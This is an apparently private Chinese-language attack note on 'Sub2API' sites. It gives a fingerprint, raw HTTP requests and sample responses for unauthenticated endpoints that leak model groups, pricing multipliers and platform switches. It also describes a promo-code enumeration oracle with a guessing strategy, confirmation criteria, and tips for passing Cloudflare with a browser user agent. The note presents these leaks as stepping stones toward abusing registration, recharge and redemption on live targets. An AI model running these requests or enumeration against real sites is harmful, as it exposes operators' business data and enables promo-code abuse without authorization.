# Sub2API 未授权信息泄露：/api/v1/model-plaza + /api/v1/settings/public

前置：Sub2API 系站点（指纹：GET /api/v1/settings/public 返回 {"code":0,"message":"success"}；前端 bundle 含 sub2api）。
无任何凭据、无 Cookie、无 Authorization。带浏览器 UA（Cloudflare 前必须）。

## 1. 全部分组 / 模型 / 定价倍率（原始请求与回显）

```
GET /api/v1/model-plaza HTTP/2
Host: <target>
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: application/json
```

```
HTTP/2 200
content-type: application/json

{"code":0,"message":"success","data":{"description":"...","groups":[
  {"id":8,"name":"DeepSeek V4.1 Flash 1017","platform":"openai","rate_multiplier":0.6,
   "models":[{"name":"deepseek-flash-1017","pricing":{...}}]}
]}}
```

实测体量 6483 字节。泄露要素：
- 全部分组 id + 内部运营命名（能看出上游渠道/机型，如 "DeepSeek V4.1 Flash 1017"）
- 每条分组的 platform（openai / anthropic / gemini ...）→ 上游对接类型
- rate_multiplier → 对外/对内计价倍率，直接反映毛利结构与 B 端批发价
- 每个分组的完整模型清单与 pricing 参数

## 2. 平台公开配置

```
GET /api/v1/settings/public HTTP/2
Host: <target>
User-Agent: <同上>
```

```
HTTP/2 200

{"code":0,"message":"success","data":{
 "registration_enabled":true,"email_verify_enabled":false,
 "turnstile_enabled":false,"payment_enabled":true,"promo_code_enabled":true, ...}}
```

开关含义与后续打法：注册开/无邮箱验证/无 Turnstile ⇒ 可匿名自助注册直取会话；支付开 ⇒ 充值链路可走通；promo 开 ⇒ 转优惠码 oracle。

## 3. 旁路：优惠码存在性 oracle（细节见条目 sub2api-validate-promo-code-unauth-enum-oracle）

```
POST /api/v1/auth/validate-promo-code
Content-Type: application/json

{"code":""}
```

- 返回 400 `Field validation for 'Code' failed on the 'required' tag` ⇒ 功能开关通过、请求已进 DB 分支
- `{"code":"HEMA"}` → 200 `{"code":0,"data":{"valid":false,"error_code":"PROMO_CODE_NOT_FOUND"}}`
- 分级：NOT_FOUND / DISABLED / EXPIRED / MAX_USED / ALREADY_USED；命中回 valid:true + data.bonus_amount
- 码空间为 16 位随机 hex，只能打语义短码（品牌名/年份/WELCOME/VIP）

## 4. 判据汇总

| 端点 | 成立判据 | 不成立 |
|---|---|---|
| /api/v1/model-plaza | 200 + data.groups[] 非空，含 rate_multiplier/models.pricing | 401 / data 为空 / 404 |
| /api/v1/settings/public | 200 + data 含 registration_enabled 等开关 | 401 / 404 |
| validate-promo-code | 空 code 得 required 校验错，猜码得 error_code | 返回 PROMO_CODE_DISABLED（功能关） |

## 5. 注意

- 全站走 Cloudflare：UA 用真浏览器串，必要时 --noproxy '*' 排除本地代理干扰。
- 全部为只读 GET，无副作用，可反复打。
- 有的实例只暴露 /settings/public 而不开 model-plaza；以实际回显判，不要凭版本假设。
- 泄露本身是 low，价值在于给注册/充值/兑换链铺路，别当成单点提权。